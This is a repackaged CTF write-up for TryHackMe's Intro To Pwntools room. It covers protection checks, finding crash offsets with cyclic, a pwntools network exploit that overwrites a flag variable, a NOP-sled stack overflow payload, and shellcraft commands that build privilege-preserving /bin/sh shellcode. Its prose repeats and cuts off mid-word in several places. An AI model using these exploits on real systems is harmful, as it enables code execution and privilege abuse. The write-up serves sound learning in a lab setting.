# TryHackMe — Intro To Pwntools

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22B4DA7B5196EEF3`
> Repository: Aymwvn/CTF-Writeups
> Original path: pwn/thm_intro-to-pwntools/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/pwn/thm_intro-to-pwntools/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TryHackMe
**Difficulty:** easy

## Description

🎯 This is my first real pwn/binary exploitation room. This writeup is written as a full personal reference — the goal is that if I come back to this in six months having forgotten everything, reading this top to bottom rebuilds the entire mental model from scratch, not just "here's what I typed."

## Concept

Reproduce the documented solution for TryHackMe — Intro To Pwntools and recover the flag.

## Objective

Reproduce the documented solution for TryHackMe — Intro To Pwntools and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 11/11 snippets parsed; none executed.

## Indicators

- Binary Protection Analysis (checksec) · Stack Canary / NX / ASLR Concepts · GDB + pwndbg · Cyclic Pattern Offset-Finding · EIP Control · Remote Exploitation (pwntools) · Shellcode

## Tools

python, pwntools, gdb, checksec, file

## Phases

### exploitation: intro2pwn1 vs intro2pwn2 — seeing protections in action, before touching any exploit

The key comparison: Why this matters — this is the whole point of the exercise: intro2pwn1 has a canary, so the moment we overflow the buffer, the corrupted canary is detected and the program safely kills itself — no exploitation possible, that's the protection working as designed. intro2pwn2 has no canary, so the overflow just corrupts memory silently until the CPU tries to execute garbage and crashes with a raw segfault — this is what a genuinely exploitable binary looks like.

```bash
checksec intro2pwn1
checksec intro2pwn2
```

### analysis: intro2pwn3 — actually finding the offset

No canary again — confirmed exploitable. Time to find *exactly* how many bytes it takes to reach EIP. First attempt — a full alphabet as input: Crashed at 0x4a4a4a4a — in ASCII, 0x4a = 'J', so this reads as 'JJJJ'. This confirms the overflow *does* reach EIP and gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone. This is exactly the problem cyclic solves. Generat

```bash
checksec intro2pwn3
```

**Expected:** gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone.

### analysis: intro2pwn3 — actually finding the offset (command 2)

No canary again — confirmed exploitable. Time to find *exactly* how many bytes it takes to reach EIP. First attempt — a full alphabet as input: Crashed at 0x4a4a4a4a — in ASCII, 0x4a = 'J', so this reads as 'JJJJ'. This confirms the overflow *does* reach EIP and gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone. This is exactly the problem cyclic solves. Generat

```bash
gdb intro2pwn3
pwndbg> r < alphabet
```

**Expected:** gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone.

### analysis: intro2pwn3 — actually finding the offset (command 3)

No canary again — confirmed exploitable. Time to find *exactly* how many bytes it takes to reach EIP. First attempt — a full alphabet as input: Crashed at 0x4a4a4a4a — in ASCII, 0x4a = 'J', so this reads as 'JJJJ'. This confirms the overflow *does* reach EIP and gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone. This is exactly the problem cyclic solves. Generat

```bash
cyclic 100
cyclic 12
```

**Expected:** gives us a rough idea (somewhere in the "J" region of the alphabet), but not the exact byte offset — brute-force reading an alphabet file to count exact position is slow and error-prone.

### analysis: Understanding the target

The vulnerable C code (test_networking.c / serve_test) defines a struct like this: Because buff and printflag sit right next to each other on the stack, overflowing buff by exactly the right amount lets us overwrite printflag directly — and the code checks: if printflag == 0xdeadbeef, it sends the flag over the network. Why this is a step up from Section 1: this time the target isn't running locally in GDB — it's a live network service. pwntools handles this with the remote() function instead of

```c
struct targets {
    char buff[32];         // MAX = 32
    volatile int printflag;
};
```

### exploitation: Building the networking exploit

Why recvn() instead of recvline(): recvline() waits for a newline character to know when to stop reading — but this service doesn't send one, so recvline() would hang forever. recvn(bytes) reads an exact known number of bytes instead, which works regardless of newlines.

```python
from pwn import *

connect = remote('127.0.0.1', 1336)

# The prompt "Give me deadbeef: " is 18 bytes — receive exactly that many
print(connect.recvn(18))

# buff is 32 bytes — fill it completely, then overwrite printflag right after
payload = b"A"*32
payload += p32(0xdeadbeef)

connect.send(payload)

# The flag response is 34 bytes long
print(connect.recvn(34))
```

### analysis: Running it — test port first, then the real port

First run (port 1336, my own local test server) confirmed the exploit logic worked correctly. Then I updated the port to the real challenge port and got the actual flag back over the network — same exploit code, just pointed at a different target, which is exactly the point of testing locally first. Flag:

```bash
python3 exploit.py
```

### analysis: Step 2 — Find the EIP offset (same cyclic technique as Section 1)

EIP landed on 0x61616174 → 'taaa'. Same exact logic as before: cyclic_find(b'taaa') gives the precise offset needed.

```bash
cyclic 300 > pattern.txt
gdb intro2pwnFinal
pwndbg> run < pattern.txt
```

### exploitation: Step 3 — Confirm control with a breakpoint (before writing real shellcode)

Why eip = p32(0xffffd510 + 200) and not just the raw ESP address: ESP points to the *very top* of the stack. If we jump exactly there, we're more likely to land on the tail end of our own return-address overwrite rather than the middle of our NOP sled. Adding an offset (+200, found through trial and error — this varies per binary) aims for somewhere comfortably in the *middle* of the NOP sled instead, maximizing the chance of a clean landing. Why the \xcc breakpoint first, before real shellcode:

```python
from pwn import *

padding = cyclic(cyclic_find(b'taaa'))
eip = p32(0xffffd510 + 200)
nop_slide = b"\x90" * 1000
shellcode = b"\xcc"   # 0xCC = breakpoint instruction — used here just to confirm control

payload = padding + eip + nop_slide + shellcode
```

**Expected:** return-address overwrite rather than the middle of our NOP sled.

### exploitation: Step 3 — Confirm control with a breakpoint (before writing real shellcode) (command 2)

Why eip = p32(0xffffd510 + 200) and not just the raw ESP address: ESP points to the *very top* of the stack. If we jump exactly there, we're more likely to land on the tail end of our own return-address overwrite rather than the middle of our NOP sled. Adding an offset (+200, found through trial and error — this varies per binary) aims for somewhere comfortably in the *middle* of the NOP sled instead, maximizing the chance of a clean landing. Why the \xcc breakpoint first, before real shellcode:

```bash
python3 payload.py > output
./intro2pwnFinal < output
```

**Expected:** return-address overwrite rather than the middle of our NOP sled.

### exploitation: Step 4 — Generating real shellcode with `shellcraft`

The output's first comment line reads: /* execve(path='/bin///sh', argv=['sh'], envp=0) */ — meaning the underlying Unix system call being used here is execve, the standard call for "replace this process with a new program" (in this case, spawning a shell). The -p privilege snag: a plain shell drops elevated privileges by default unless explicitly told not to. So the actual shellcode generation adds '-p' to the argument array: This produces the final raw shellcode string, ready to paste directly

```bash
shellcraft i386.linux.sh -f a
```

### exploitation: Step 4 — Generating real shellcode with `shellcraft` (command 2)

The output's first comment line reads: /* execve(path='/bin///sh', argv=['sh'], envp=0) */ — meaning the underlying Unix system call being used here is execve, the standard call for "replace this process with a new program" (in this case, spawning a shell). The -p privilege snag: a plain shell drops elevated privileges by default unless explicitly told not to. So the actual shellcode generation adds '-p' to the argument array: This produces the final raw shellcode string, ready to paste directly

```bash
shellcraft i386.linux.execve "/bin///sh" "['sh', '-p']" -f s
```

## Lessons Learned

- Protections exist in layers, and each one changes what a crash even looks like. A canary turns an overflow into a clean, safe termination; its absence turns the exact same overflow into full control of execution. Reading *how* something crashes is diagnostic information, not just noise.
- cyclic replaces manual offset-counting with something reliable and repeatable. Trying to count "how many A's until it crashes" by hand doesn't scale — a unique pattern plus a lookup function does.
- Confirm control before committing to a complex payload. The \xcc breakpoint step wasn't strictly necessary to get the flag, but it turned "did my whole chain of reasoning actually work?" into a yes/no answer *before* debugging a much more complex shellcode payload blind.
- NX and stack-executing shellcode are directly opposed — understanding *why* NX has to be off for this specific technique to work (rather than just following steps) is what makes this transferable knowledge instead of memorized commands.
- This is genuinely the deep end of what I've done so far — noticeably harder than Reversing ELF, and that's expected; pwn is a different skill tier. Some answers above are marked unconfirmed rather than guessed — that's intentional, since guessing and writing it as fact would make this reference wors

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `pwn/thm_intro-to-pwntools/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/pwn/thm_intro-to-pwntools/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
